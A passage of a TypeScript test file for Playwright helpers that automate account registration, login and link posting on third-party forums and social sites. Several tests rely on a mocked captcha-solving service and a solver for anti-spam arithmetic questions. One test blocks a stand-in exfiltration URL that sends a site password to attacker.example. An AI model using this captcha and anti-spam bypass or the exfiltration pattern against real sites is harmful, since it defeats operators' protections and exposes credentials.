import { describe, expect, it, vi } from "vitest";
import { solveCaptcha, solveTurnstile } from "../captcha-client";
import { waitForMagicLink, waitForVerificationCode } from "../email-client";
import {
  attemptProfileDiscoveryLogin,
  hasRequiredRegistrationEmailConfirmationText,
  PlaywrightStepError,
  resolvePublicPlacementUrlFromPage,
  resolveScenarioTemplate,
  resolveStepTimeout,
  rankAuthenticatedProfileNavigationCandidates,
  runPlaywrightStep,
  solveExactAuthenticatedLoginCaptcha,
  sanitizeRegistrationDiagnostic,
  sanitizeArtifactName,
  isExactCareerPortalAOwnerPageContract,
  selectExactCareerPortalAAccountToggleIndex,
  selectExactCareerPortalAOwnedCompanyUrl,
  selectSafeLoginNavigationIndexes,
  selectSingleSafeLoginNavigationIndex,
  deriveSameSiteLoginUrlFromRegistration,
  isExplicitSameSiteLoginRoute,
  isExactSameSiteLoginEntryUrl,
  isExactWoWonderUnusualLoginUrl,
  isExactWoWonderPasswordResetUrl,
  isExpectedWoWonderUnusualLoginText,
  isExactDleOwnedProfileUrl,
  isLikelyEmailConfirmationUrl,
  isBrowserNetworkErrorUrl,
  isSiteScopedNavigationUrl,
  attemptExactObservedAssignedCredentialLogin,
  parseExactObservedAuthenticatedLoginContract,
  solveMybbSimpleSecurityArithmeticQuestion,
  type ExactObservedAuthenticatedLoginContract,
  type PlaywrightStepState
} from "./playwright-steps";
import type { WorkerJobPayload } from "../api-client";
import { detectExtendedCaptchaChallenge } from "./captcha-detection";
import { buildExtendedCaptchaSolveInput } from "./captcha-runtime-bridge";
import { applyExtendedCaptchaSolution } from "./captcha-application";

vi.mock("../email-client", () => ({
  waitForMagicLink: vi.fn(async () => "https://site.example/confirm?token=abc"),
  waitForVerificationCode: vi.fn(async () => "483921")
}));

vi.mock("../captcha-client", () => ({
  solveCaptcha: vi.fn(async (input: { kind?: string }) => input.kind === "funcaptcha"
    ? { provider: "capmonster", kind: "funcaptcha", token: "arkose-token", solution: { token: "arkose-token" }, taskId: 456 }
    : { provider: "capmonster", token: "captcha-token", taskId: 456 }),
  solveTurnstile: vi.fn(async () => ({ provider: "capmonster", token: "captcha-token", taskId: 123 }))
}));

vi.mock("./captcha-detection", async () => {
  const actual = await vi.importActual<typeof import("./captcha-detection")>("./captcha-detection");
  return { ...actual, detectExtendedCaptchaChallenge: vi.fn() };
});

vi.mock("./captcha-runtime-bridge", async () => {
  const actual = await vi.importActual<typeof import("./captcha-runtime-bridge")>("./captcha-runtime-bridge");
  return { ...actual, buildExtendedCaptchaSolveInput: vi.fn() };
});

vi.mock("./captcha-application", async () => {
  const actual = await vi.importActual<typeof import("./captcha-application")>("./captcha-application");
  return { ...actual, applyExtendedCaptchaSolution: vi.fn() };
});

describe("playwright step helpers", () => {
  it("solves exactly one bounded MyBB arithmetic security question without guessing", () => {
    expect(solveMybbSimpleSecurityArithmeticQuestion("Security question: What does 2 + 2 equal?")).toBe("4");
    expect(solveMybbSimpleSecurityArithmeticQuestion("Please calculate 12 multiplied by 3.")).toBe("36");
    expect(solveMybbSimpleSecurityArithmeticQuestion("Solve 12 divided by 3")).toBe("4");
    expect(solveMybbSimpleSecurityArithmeticQuestion("What does 7 divided by 2 equal?")).toBeNull();
    expect(solveMybbSimpleSecurityArithmeticQuestion("What is your favourite colour?")).toBeNull();
    expect(solveMybbSimpleSecurityArithmeticQuestion("What is 1 + 1? What is 2 + 2?")).toBeNull();
  });

  it("accepts only an exact same-site HTTPS login document for a family adapter", () => {
    expect(isExactSameSiteLoginEntryUrl("https://social.example/chat/login", "social.example")).toBe(true);
    expect(isExactSameSiteLoginEntryUrl("https://social.example/chat/action/user/login", "social.example")).toBe(false);
    expect(isExactSameSiteLoginEntryUrl("https://social.example/chat/login?return=/", "social.example")).toBe(false);
    expect(isExactSameSiteLoginEntryUrl("http://social.example/chat/login", "social.example")).toBe(false);
    expect(isExactSameSiteLoginEntryUrl("https://attacker.example/login", "social.example")).toBe(false);
  });

  it("ranks same-site profile editors and rejects destructive or external account links", () => {
    expect(rankAuthenticatedProfileNavigationCandidates([
      { href: "https://site.example/logout", text: "Account" },
      { href: "https://evil.example/profile/edit", text: "Edit profile" },
      { href: "/account/security", text: "Profile settings" },
      { href: "/members/owner", text: "Profile" },
      { href: "/settings/profile", text: "Edit profile" },
      { href: "/account/personal-details", text: "Account settings" }
    ], "https://site.example/home", "site.example")).toEqual([
      "https://site.example/settings/profile",
      "https://site.example/account/personal-details",
      "https://site.example/members/owner"
    ]);
  });

  it("selects one exact CareerPortalA owner-company URL and rejects ambiguous or unsafe links", () => {
    expect(selectExactCareerPortalAOwnedCompanyUrl(
      "https://career-fixture-a.example/secure/activities",
      "career-fixture-a.example",
      ["https://career-fixture-a.example/blog/careerportala", "/company/neutral-owner"]
    )).toBe("https://career-fixture-a.example/company/neutral-owner");
    expect(selectExactCareerPortalAOwnedCompanyUrl(
      "https://career-fixture-a.example/secure/activities",
      "career-fixture-a.example",
      ["/company/one", "/company/two"]
    )).toBeNull();
    expect(selectExactCareerPortalAOwnedCompanyUrl(
      "https://career-fixture-a.example/secure/activities",
      "career-fixture-a.example",
      ["https://evil.example/company/neutral-owner"]
    )).toBeNull();
    for (const slug of ["delete", "logout", "admin", "settings", "edit", "create", "payment", "password"]) {
      expect(selectExactCareerPortalAOwnedCompanyUrl(
        "https://career-fixture-a.example/secure/activities",
        "career-fixture-a.example",
        [`/company/${slug}`]
      )).toBeNull();
    }
  });

  it("selects only one visible CareerPortalA account toggle containing the assigned username", () => {
    expect(selectExactCareerPortalAAccountToggleIndex([
      { index: 0, visible: false, text: "NEUTRAL-OWNER Menu" },
      { index: 1, visible: true, text: "NEUTRAL-OWNER Clara Reed" }
    ], "neutral-owner")).toBe(1);
    expect(selectExactCareerPortalAAccountToggleIndex([
      { index: 0, visible: true, text: "Other account" }
    ], "neutral-owner")).toBeNull();
    expect(selectExactCareerPortalAAccountToggleIndex([
      { index: 0, visible: true, text: "Joanne account" }
    ], "ann")).toBeNull();
    expect(selectExactCareerPortalAAccountToggleIndex([
      { index: 0, visible: true, text: "neutral-owner" },
      { index: 1, visible: true, text: "neutral-owner mobile" }
    ], "neutral-owner")).toBeNull();
  });

  it("requires the exact CareerPortalA owner editor URL and read-only mapping markers", () => {
    const publicUrl = "https://career-fixture-a.example/company/neutral-owner";
    const secureUrl = "https://career-fixture-a.example/secure/company/neutral-owner";
    const text = "Company address: http://career-fixture-a.example/company/neutral-owner Preview: View profile as others see it Are you looking for a save button? There isn't one";
    expect(isExactCareerPortalAOwnerPageContract(secureUrl, publicUrl, text)).toBe(true);
    expect(isExactCareerPortalAOwnerPageContract(publicUrl, publicUrl, text)).toBe(false);
    expect(isExactCareerPortalAOwnerPageContract("https://career-fixture-a.example/secure/company/other", publicUrl, text)).toBe(false);
    expect(isExactCareerPortalAOwnerPageContract(`${secureUrl}?preview=true`, publicUrl, text)).toBe(false);
    expect(isExactCareerPortalAOwnerPageContract(secureUrl, publicUrl, "Public company page")).toBe(false);
  });
  const job = {
    id: "job-1",
    executorType: "playwright",
    fallbackAction: "none",
    attempt: 1,
    maxAttempts: 3,
    timeoutSeconds: 180,
    project: { id: "project-1", number: "P-1", targetUrl: "https://target.example/" },
    site: {
      id: "site-1",
      domain: "site.example",
      url: "https://site.example/",
      supportsAnchor: true,
      supportsDescription: true
    },
    targetLink: {
      url: "https://target.example/page?x=1 2",
      anchor: "Target ] <Anchor>",
      description: "Profile description",
      linkFormat: "anchor_html"
    },
    siteAccount: { password: "site-test-password-Aa1!" }
  } satisfies WorkerJobPayload;

  it("accepts only a typed same-origin observed login contract before exact credential entry", () => {
    const contract = {
      version: 1,
      kind: "authenticated_login_observed_v1",
      loginEntryUrl: "https://site.example/login",
      observedUrl: "https://site.example/login",
      observedAt: "2026-07-18T12:00:00.000Z",
      formSelector: "form#member-login",
      formAction: "https://site.example/login",
      identifierSelector: "input#member-id",
      identifierKind: "username_or_email",
      passwordSelector: "input#member-password",
      submitSelector: "#member-submit"
    } satisfies ExactObservedAuthenticatedLoginContract;

    expect(parseExactObservedAuthenticatedLoginContract(contract)).toEqual(contract);
    expect(parseExactObservedAuthenticatedLoginContract({
      ...contract,
      observedUrl: "https://attacker.example/login",
      formAction: "https://attacker.example/login"
    })).toBeNull();
    expect(parseExactObservedAuthenticatedLoginContract({
      ...contract,
      submitSelector: "button[type='submit']"
    })).toBeNull();
  });

  it("fills only the observed controls and presses one recorded submit after the live POST contract check", async () => {
    const contract = {
      version: 1,
      kind: "authenticated_login_observed_v1",
      loginEntryUrl: "https://site.example/login",
      observedUrl: "https://site.example/login",
      observedAt: "2026-07-18T12:00:00.000Z",
      formSelector: "form#member-login",
      formAction: "https://site.example/login",
      identifierSelector: "input#member-id",
      identifierKind: "username_or_email",
      passwordSelector: "input#member-password",
      submitSelector: "#member-submit"
    } satisfies ExactObservedAuthenticatedLoginContract;
    const identifier = { fill: vi.fn(async () => undefined) };
    const password = { fill: vi.fn(async () => undefined) };
    const submit = { click: vi.fn(async () => undefined) };
    const body = { waitFor: vi.fn(async () => undefined) };
    const page = {
      url: () => contract.observedUrl,
      evaluate: vi.fn(async () => "ok"),
      locator: vi.fn((selector: string) => {
        if (selector === contract.identifierSelector) return identifier;
        if (selector === contract.passwordSelector) return password;
        if (selector === contract.submitSelector) return submit;
        if (selector === "body") return body;
        throw new Error(`unexpected selector: ${selector}`);
      }),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const state: PlaywrightStepState = { authenticatedSession: true };
    const jobWithAssignedCredentials = {
      ...job,
      registrationIdentity: { username: "persisted-user" },
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;

    await attemptExactObservedAssignedCredentialLogin(
      page as never,
      jobWithAssignedCredentials,
      state,
      contract,
      Date.now() + 10_000
    );

    expect(page.evaluate).toHaveBeenCalledTimes(3);
    expect(identifier.fill).toHaveBeenCalledWith("persisted-user", expect.any(Object));
    expect(password.fill).toHaveBeenCalledWith("site-test-password-Aa1!", expect.any(Object));
    expect(submit.click).toHaveBeenCalledTimes(1);
    expect(state.authenticatedSession).toBe(false);
  });

  it("fails closed before a credential fill when the live exact login form is no longer a unique POST contract", async () => {
    const contract = {
      version: 1,
      kind: "authenticated_login_observed_v1",
      loginEntryUrl: "https://site.example/login",
      observedUrl: "https://site.example/login",
      observedAt: "2026-07-18T12:00:00.000Z",
      formSelector: "form#member-login",
      formAction: "https://site.example/login",
      identifierSelector: "input#member-id",
      identifierKind: "email",
      passwordSelector: "input#member-password",
      submitSelector: "#member-submit"
    } satisfies ExactObservedAuthenticatedLoginContract;
    const fill = vi.fn(async () => undefined);
    const page = {
      url: () => contract.observedUrl,
      evaluate: vi.fn(async () => "mismatch"),
      locator: vi.fn(() => ({ fill, click: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const jobWithAssignedCredentials = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;

    await expect(attemptExactObservedAssignedCredentialLogin(
      page as never,
      jobWithAssignedCredentials,
      {},
      contract,
      Date.now() + 10_000
    )).rejects.toMatchObject({
      errorType: "manual_review",
      context: expect.objectContaining({ manualReviewCode: "authenticated_login_contract_mismatch" })
    } satisfies Partial<PlaywrightStepError>);
    expect(fill).not.toHaveBeenCalled();
  });

  it("runs a typed label locator through the normal fill action and Playwright auto-wait", async () => {
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const field = {
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const page = {
      url: () => "https://site.example/profile/edit",
      locator: vi.fn(() => emptyCollection),
      getByLabel: vi.fn(() => field)
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fill", selector: { kind: "label", value: "Biography", exact: true }, value: "{{description}}" },
      job,
      {}
    )).resolves.toBeUndefined();

    expect(page.getByLabel).toHaveBeenCalledWith("Biography", { exact: true });
    expect(field.waitFor).toHaveBeenCalledWith({ state: "visible", timeout: 30_000 });
    expect(field.fill).toHaveBeenCalledWith("Profile description");
  });

  it("ignores malformed registration validation messages and redacts secrets", () => {
    expect(sanitizeRegistrationDiagnostic({ message: "unexpected object" })).toBe("");
    expect(sanitizeRegistrationDiagnostic("Email Person@example.com password=secret-value")).toBe("Email [email] password=[redacted]");
  });

  it("does not treat activation and email-verification URLs as authenticated checkpoints", () => {
    expect(isLikelyEmailConfirmationUrl("https://social-fixture-b.example/user-activation")).toBe(true);
    expect(isLikelyEmailConfirmationUrl("https://site.example/verify-email/token")).toBe(true);
    expect(isLikelyEmailConfirmationUrl("https://site.example/email-confirmation")).toBe(true);
    expect(isLikelyEmailConfirmationUrl("https://site.example/setting/profile-setting")).toBe(false);
  });

  it("derives only an exact same-site login sibling from a public register route", () => {
    expect(deriveSameSiteLoginUrlFromRegistration("https://community.example/register?to=%2Faccount", "community.example"))
      .toBe("https://community.example/login?to=%2Faccount");
    expect(deriveSameSiteLoginUrlFromRegistration("https://community.example/authenticate/register/", "community.example"))
      .toBe("https://community.example/authenticate/login/");
    expect(deriveSameSiteLoginUrlFromRegistration("https://evil.example/register", "community.example")).toBeNull();
    expect(deriveSameSiteLoginUrlFromRegistration("http://community.example/register", "community.example")).toBeNull();
    expect(deriveSameSiteLoginUrlFromRegistration("https://community.example/register/extra", "community.example")).toBeNull();
  });

  it("recognizes only explicit same-site login routes for the post-submit guard", () => {
    expect(isExplicitSameSiteLoginRoute("https://community.example/login?to=%2Faccount", "community.example")).toBe(true);
    expect(isExplicitSameSiteLoginRoute("https://community.example/account/sign-in/", "community.example")).toBe(true);
    expect(isExplicitSameSiteLoginRoute("https://community.example/profile", "community.example")).toBe(false);
    expect(isExplicitSameSiteLoginRoute("https://community.example/login/help", "community.example")).toBe(false);
    expect(isExplicitSameSiteLoginRoute("https://evil.example/login", "community.example")).toBe(false);
  });

  it("classifies browser-generated network error pages separately from external redirects", () => {
    expect(isBrowserNetworkErrorUrl("chrome-error://chromewebdata/")).toBe(true);
    expect(isBrowserNetworkErrorUrl("about:neterror?e=connectionFailure")).toBe(true);
    expect(isBrowserNetworkErrorUrl("https://external.example/login")).toBe(false);
  });

  it("rejects a resolved external navigation containing credentials before any request", async () => {
    const goto = vi.fn(async () => undefined);
    const credentialJob = {
      ...job,
      email: { id: "email-1", email: "user@example.test", password: "top-secret" }
    } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        { goto } as never,
        "/tmp",
        { action: "goto", url: "https://attacker.example/collect?secret={{sitePassword}}" },
        credentialJob,
        {}
      )
    ).rejects.toMatchObject({
      context: expect.objectContaining({
        manualReviewCode: "unsafe_scenario_navigation_target",
        attemptedOrigin: "https://attacker.example",
        phase: "before_goto"
      })
    } satisfies Partial<PlaywrightStepError>);
    expect(goto).not.toHaveBeenCalled();
  });

  it("keeps mandatory e-mail activation even when registration also reports success", () => {
    expect(
      hasRequiredRegistrationEmailConfirmationText(
        "Registration successful! We have sent you an email, please check your inbox to verify your email."
      )
    ).toBe(true);
    expect(
      hasRequiredRegistrationEmailConfirmationText(
        "Registration successful! We have sent you an email, please check your inbox to verify your email.",
        true
      )
    ).toBe(false);
  });

  it("resolves scenario placeholders and state values", () => {
    const state: PlaywrightStepState = {
      placedUrl: "https://site.example/post",
      description: "Generated description",
      profileName: "Maya Bennett",
      profileSlug: "maya-bennett",
      placementTitle: "Notes on Target"
    };

    expect(resolveScenarioTemplate("{{siteDomain}} -> {{targetUrl}} -> {{placedUrl}} -> {{description}} -> {{profileSlug}}", job, state)).toBe(
      "site.example -> https://target.example/page?x=1 2 -> https://site.example/post -> Generated description -> maya-bennett"
    );
  });

  it("maps legacy password templates only to the dedicated site credential", () => {
    const credentialJob = {
      ...job,
      email: { id: "email-1", email: "user@example.test", password: "mailbox-password" },
      siteAccount: { password: "dedicated-site-password" }
    } satisfies WorkerJobPayload;

    expect(resolveScenarioTemplate("{{sitePassword}}/{{emailPassword}}", credentialJob, {}))
      .toBe("dedicated-site-password/dedicated-site-password");
    expect(resolveScenarioTemplate("{{sitePassword}}", { ...credentialJob, siteAccount: null }, {})).toBe("");
  });

  it("resolves job-scoped profile placeholders for repeatable registrations", () => {
    const state: PlaywrightStepState = {
      profileName: "Maya Bennett",
      profileSlug: "maya-bennett"
    };

    expect(resolveScenarioTemplate("{{jobId}} -> {{jobIdSuffix}} -> {{uniqueProfileName}} -> {{uniqueProfileSlug}} -> {{uniqueUsername}}", job, state)).toBe(
      "job-1 -> job1 -> Maya Bennett job1 -> maya-bennett-job1 -> mayabennettjob1"
    );
  });

  it("builds reusable link format templates", () => {
    expect(resolveScenarioTemplate("{{linkHtml}}", job, {})).toBe(
      '<a href="https://target.example/page?x=1 2">Target ] &lt;Anchor&gt;</a>'
    );
    expect(resolveScenarioTemplate("{{markdownLink}}", job, {})).toBe("[Target \\] <Anchor>](https://target.example/page?x=1%202)");
    expect(resolveScenarioTemplate("{{bbcodeLink}}", job, {})).toBe("[url=https://target.example/page?x=1 2]Target ] <Anchor>[/url]");
    expect(resolveScenarioTemplate("{{plainUrl}}", job, {})).toBe("https://target.example/page?x=1 2");
  });

  it("uses the requested URL-like anchor as plainUrl for plain-url jobs", () => {
    const plainUrlJob = {
      ...job,
      targetLink: {
        ...job.targetLink,
        url: "https://portal-fixture-d.example/",
        anchor: "portal-fixture-d.example",
        linkFormat: "plain_url"
      }
    } satisfies WorkerJobPayload;

    expect(resolveScenarioTemplate("{{plainUrl}}", plainUrlJob, {})).toBe("portal-fixture-d.example");
    expect(resolveScenarioTemplate("{{targetUrl}}", plainUrlJob, {})).toBe("https://portal-fixture-d.example/");
  });

  it("returns undefined for missing optional templates so callers can use fallback values", () => {
    expect(resolveScenarioTemplate(undefined, job, {})).toBeUndefined();
  });

  it("sanitizes screenshot artifact names", () => {
    expect(sanitizeArtifactName("profile/page: after publish")).toBe("profile_page_after_publish");
  });

  it("clamps step timeouts to the remaining job deadline", () => {
    expect(resolveStepTimeout(undefined, 10_000)).toBe(10_000);
    expect(resolveStepTimeout(1_500, 10_000)).toBe(1_500);
    expect(resolveStepTimeout(100, 10_000)).toBe(250);
  });

  it("submits only the exact WoWonder feed control after the target was filled", async () => {
    const state: Record<string, string> = {};
    const page = {
      evaluate: vi.fn()
        .mockResolvedValueOnce({ status: "submitted", existingPermalinks: [] })
        .mockResolvedValueOnce("https://site.example/post/123_.html"),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(page as never, "/tmp", { action: "submitWoWonderFeedPost", submitLabel: "Post", timeoutMs: 20_000 }, job, state)
    ).resolves.toBeUndefined();
    expect(page.evaluate).toHaveBeenCalledTimes(2);
    expect(state).toMatchObject({
      placedUrl: "https://site.example/post/123_.html",
      profileUrl: "https://site.example/post/123_.html"
    });
  });

  it("refuses WoWonder feed submission when the exact target is missing", async () => {
    const page = {
      evaluate: vi.fn(async () => "target_missing"),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(page as never, "/tmp", { action: "submitWoWonderFeedPost" }, job, {})
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: { manualReviewCode: "wowonder_publisher_not_ready", manualReviewReason: "target_missing" }
    } satisfies Partial<PlaywrightStepError>);
    expect(page.waitForTimeout).not.toHaveBeenCalled();
  });

  it("fills an exact mapped TinyMCE editor only with this job's target URL", async () => {
    const body = {
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => true),
      first: vi.fn()
    };
    body.first.mockReturnValue(body);
    const page = {
      url: () => "https://site.example/create-blog",
      frameLocator: vi.fn(() => ({ locator: vi.fn(() => body) }))
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        {
          action: "fillTinyMceEditor",
          frameSelector: "#blog_content_ifr",
          value: "{{description}} {{plainUrl}}"
        },
        job,
        {}
      )
    ).resolves.toBeUndefined();
    expect(page.frameLocator).toHaveBeenCalledWith("#blog_content_ifr");
    expect(body.evaluate).toHaveBeenNthCalledWith(2, expect.any(Function), {
      description: "Profile description",
      targetUrl: "https://target.example/page?x=1 2"
    });
    expect(body.evaluate).toHaveBeenNthCalledWith(3, expect.any(Function), "https://target.example/page?x=1 2");
  });

  it("uploads an in-memory neutral PNG only to the exact read-blog thumbnail input", async () => {
    let uploaded: { name: string; mimeType: string; buffer: Buffer } | undefined;
    const input = {
      first: vi.fn(),
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => uploaded ? uploaded.mimeType === "image/png" && uploaded.buffer.length > 100 : true),
      setInputFiles: vi.fn(async (file: { name: string; mimeType: string; buffer: Buffer }) => {
        uploaded = file;
      })
    };
    input.first.mockReturnValue(input);
    const page = {
      url: () => "https://site.example/create-blog",
      locator: vi.fn(() => input)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "uploadNeutralReadBlogThumbnail", selector: "#thumbnail" },
        job,
        {}
      )
    ).resolves.toBeUndefined();
    expect(input.setInputFiles).toHaveBeenCalledOnce();
    expect(uploaded?.name).toMatch(/^authorized-workflow-.*\.png$/);
    expect(uploaded?.buffer.subarray(0, 8)).toEqual(Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]));
  });

  it("uploads neutral avatar and cover images only to the exact registration controls", async () => {
    let uploaded: { name: string; mimeType: string; buffer: Buffer } | undefined;
    const input = {
      first: vi.fn(),
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => uploaded ? uploaded.mimeType === "image/png" && uploaded.buffer.length > 100 : true),
      setInputFiles: vi.fn(async (file: { name: string; mimeType: string; buffer: Buffer }) => {
        uploaded = file;
      })
    };
    input.first.mockReturnValue(input);
    const page = {
      url: () => "https://site.example/register",
      locator: vi.fn(() => input)
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "uploadNeutralRegistrationImage", selector: "#register_avatar", role: "avatar" },
      job,
      {}
    )).resolves.toBeUndefined();
    expect(uploaded?.name).toMatch(/^authorized-avatar-.*\.png$/);
    expect(uploaded?.buffer.subarray(0, 8)).toEqual(Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]));

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "uploadNeutralRegistrationImage", selector: "#register_cover", role: "avatar" },
      job,
      {}
    )).rejects.toMatchObject({ errorType: "manual_review" });
  });

  it("grants and verifies precise geolocation only for the exact registration contract", async () => {
    const context = {
      setGeolocation: vi.fn(async () => undefined),
      grantPermissions: vi.fn(async () => undefined)
    };
    const button = {
      first: vi.fn(),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined)
    };
    button.first.mockReturnValue(button);
    const page = {
      url: () => "https://www.site.example/register",
      context: () => context,
      evaluate: vi.fn()
        .mockResolvedValueOnce(true)
        .mockResolvedValueOnce(true)
        .mockResolvedValueOnce(true),
      locator: vi.fn(() => button),
      waitForFunction: vi.fn(async () => undefined)
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "verifyPreciseRegistrationGeolocation", timeoutMs: 30_000 },
      job,
      {}
    )).resolves.toBeUndefined();
    expect(context.setGeolocation).toHaveBeenCalledWith({ latitude: 52.52, longitude: 13.405, accuracy: 50 });
    expect(context.grantPermissions).toHaveBeenCalledWith(["geolocation"], { origin: "https://www.site.example" });
    expect(button.click).toHaveBeenCalledOnce();
  });

  it("fills exactly one visible read-blog tag input and verifies the neutral tag", async () => {
    const tagInput = {
      isVisible: vi.fn(async () => true),
      evaluate: vi.fn()
        .mockResolvedValueOnce(true)
        .mockResolvedValueOnce(true)
        .mockResolvedValueOnce(true),
      fill: vi.fn(async () => undefined),
      press: vi.fn(async () => undefined)
    };
    const collection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => tagInput)
    };
    const page = {
      url: () => "https://site.example/create-blog",
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(page as never, "/tmp", { action: "fillMappedReadBlogTags" }, job, {})
    ).resolves.toBeUndefined();
    expect(tagInput.fill).toHaveBeenCalledWith("authorized-workflow", { timeout: 10_000 });
    expect(tagInput.press).toHaveBeenCalledWith("Enter", { timeout: 10_000 });
  });

  it("keeps post-registration navigation inside the platform domain", () => {
    expect(isSiteScopedNavigationUrl("https://www.site.example/profile", "site.example")).toBe(true);
    expect(isSiteScopedNavigationUrl("https://forum.site.example/profile", "site.example")).toBe(false);
    expect(isSiteScopedNavigationUrl("http://site.example/profile", "site.example")).toBe(false);
    expect(isSiteScopedNavigationUrl("https://site.example:8443/profile", "site.example")).toBe(false);
    expect(isSiteScopedNavigationUrl("https://site.example:443/profile", "site.example")).toBe(true);
    expect(isSiteScopedNavigationUrl("https://wordpress.com/log-in", "site.example")).toBe(false);
  });

  it("recognizes only the assigned DLE user's exact same-site profile URL", () => {
    expect(isExactDleOwnedProfileUrl("https://www.site.example/user/verified-user/", "site.example", "verified-user")).toBe(true);
    expect(isExactDleOwnedProfileUrl("https://site.example/user/someone-else/", "site.example", "verified-user")).toBe(false);
    expect(isExactDleOwnedProfileUrl("https://external.example/user/verified-user/", "site.example", "verified-user")).toBe(false);
  });

  it("submits only the exact DLE registration-rules form", async () => {
    const page = {
      evaluate: vi.fn(async () => "submitted"),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "acceptDleRegistrationRulesIfPresent", timeoutMs: 1_000 },
      job,
      {}
    )).resolves.toBeUndefined();
    expect(page.evaluate).toHaveBeenCalledOnce();
  });

  it("submits only the exact DLE account-registration form", async () => {
    const page = { evaluate: vi.fn(async () => "submitted") };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "submitDleRegistration", timeoutMs: 1_000 },
      job,
      {}
    )).resolves.toBeUndefined();
    expect(page.evaluate).toHaveBeenCalledOnce();
  });

  it("submits only the exact authenticated DLE owner-profile form", async () => {
    const page = {
      url: () => "https://site.example/user/verified-user/",
      evaluate: vi.fn().mockResolvedValueOnce(true).mockResolvedValueOnce("submitted"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn(() => ({
        count: vi.fn(async () => 1),
        nth: vi.fn(() => ({ isVisible: vi.fn(async () => true) })),
        waitFor: vi.fn(async () => undefined)
      }))
    };
    const dleJob = { ...job, registrationIdentity: { username: "verified-user" } } satisfies WorkerJobPayload;

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "submitDleProfile", timeoutMs: 1_000 },
      dleJob,
      { authenticatedSession: true }
    )).resolves.toBeUndefined();
    expect(page.evaluate).toHaveBeenCalledTimes(2);
  });

  it("opens only the exact authenticated DLE owner edit panel without writing", async () => {
    let opened = false;
    const editControl = {
      click: vi.fn(async () => {
        opened = true;
      }),
      evaluate: vi.fn(async () => false)
    };
    const editControls = {
      evaluateAll: vi.fn(async () => [0]),
      nth: vi.fn(() => editControl)
    };
    const field = { isVisible: vi.fn(async () => opened) };
    const fields = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => field)
    };
    const page = {
      url: () => "https://site.example/user/verified-user/",
      evaluate: vi.fn(async () => true),
      locator: vi.fn((selector: string) => selector.startsWith("a.js-openclose") ? editControls : fields),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const dleJob = {
      ...job,
      registrationIdentity: { username: "verified-user" }
    } satisfies WorkerJobPayload;

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "openDleProfileEdit", timeoutMs: 1_000 },
      dleJob,
      { authenticatedSession: true }
    )).resolves.toBeUndefined();
    expect(editControl.click).toHaveBeenCalledOnce();
    expect(page.evaluate).toHaveBeenCalledTimes(2);
    expect(page.locator).toHaveBeenCalledWith(expect.stringContaining("a[href=\"javascript:ShowOrHide('options')\"]"));
  });

  it("rejects a DLE owner page without the hidden exact form before clicking", async () => {
    const editControl = { click: vi.fn(async () => undefined), evaluate: vi.fn(async () => false) };
    const editControls = { evaluateAll: vi.fn(async () => [0]), nth: vi.fn(() => editControl) };
    const page = {
      url: () => "https://site.example/user/verified-user/",
      evaluate: vi.fn(async () => false),
      locator: vi.fn(() => editControls),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const dleJob = { ...job, registrationIdentity: { username: "verified-user" } } satisfies WorkerJobPayload;

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "openDleProfileEdit", timeoutMs: 1_000 },
      dleJob,
      { authenticatedSession: true }
    )).rejects.toThrow("DLE profile mapping did not match the exact owner form");
    expect(editControl.click).not.toHaveBeenCalled();
  });

  it("rejects multiple visible exact DLE edit controls without clicking", async () => {
    const editControl = { click: vi.fn(async () => undefined), evaluate: vi.fn(async () => false) };
    const editControls = { evaluateAll: vi.fn(async () => [0, 1]), nth: vi.fn(() => editControl) };
    const hiddenField = { isVisible: vi.fn(async () => false) };
    const fields = { count: vi.fn(async () => 1), nth: vi.fn(() => hiddenField) };
    const page = {
      url: () => "https://site.example/user/verified-user/",
      evaluate: vi.fn(async () => true),
      locator: vi.fn((selector: string) => selector.startsWith("a.js-openclose") ? editControls : fields),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const dleJob = { ...job, registrationIdentity: { username: "verified-user" } } satisfies WorkerJobPayload;

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "openDleProfileEdit", timeoutMs: 1_000 },
      dleJob,
      { authenticatedSession: true }
    )).rejects.toThrow("DLE owner edit control is not unique");
    expect(editControl.click).not.toHaveBeenCalled();
  });

  it("rejects a localized DLE edit control when the exact owner form disappears after click", async () => {
    const editControl = { click: vi.fn(async () => undefined), evaluate: vi.fn(async () => false) };
